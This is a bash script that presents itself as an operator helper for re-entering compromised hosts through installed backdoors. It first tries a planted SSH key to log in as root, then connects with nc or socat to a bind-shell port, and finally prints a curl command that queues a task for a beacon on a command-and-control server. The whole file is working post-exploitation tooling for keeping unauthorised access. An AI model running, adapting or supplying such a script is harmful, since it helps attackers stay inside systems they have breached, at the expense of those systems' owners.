#!/usr/bin/env bash
# reconnect.sh - operator-side helper: re-enter a host that has a gate installed.
#
# usage: reconnect.sh <host> [user] [ssh-key]
#   host     target address
#   user     ssh user (default: root)
#   ssh-key  private key path (default: ~/.ssh/pwnix_bd)
#
# Order:
#   1. ssh with the planted key (SSH_PORT, default 22)
#   2. raw TCP to the socket gate (GATE_PORT, default 47821)
#   3. print the beacon queueing command instead of guessing
set -euo pipefail

HOST="${1:?usage: reconnect.sh <host> [user] [ssh-key]}"
USER_NAME="${2:-root}"
KEY="${3:-$HOME/.ssh/pwnix_bd}"
SSH_PORT="${SSH_PORT:-22}"
GATE_PORT="${GATE_PORT:-47821}"

if ssh -i "$KEY" -p "$SSH_PORT" -o IdentitiesOnly=yes -o ConnectTimeout=6 \
     -o StrictHostKeyChecking=accept-new "$USER_NAME@$HOST" 'id' >/dev/null 2>&1; then
  exec ssh -i "$KEY" -p "$SSH_PORT" -o IdentitiesOnly=yes "$USER_NAME@$HOST"
fi

echo "[reconnect] ssh key gate failed, trying socket gate on $HOST:$GATE_PORT" >&2
if command -v nc >/dev/null 2>&1 && nc -z -w 3 "$HOST" "$GATE_PORT" 2>/dev/null; then
  if command -v socat >/dev/null 2>&1; then
    exec socat - "TCP:$HOST:$GATE_PORT"
  fi
  exec nc "$HOST" "$GATE_PORT"
fi

echo "[reconnect] no direct gate reachable." >&2
echo "[reconnect] if the beacon gate is deployed, queue a task on the control endpoint:" >&2
echo "  curl -sS -X POST -H 'X-Gate-Token: <TOKEN>' --data-binary @task.sh 'https://<CONTROL>/task?host=<HOST_ID>'" >&2
echo "  # result comes back on GET  'https://<CONTROL>/result?host=<HOST_ID>'" >&2
exit 1
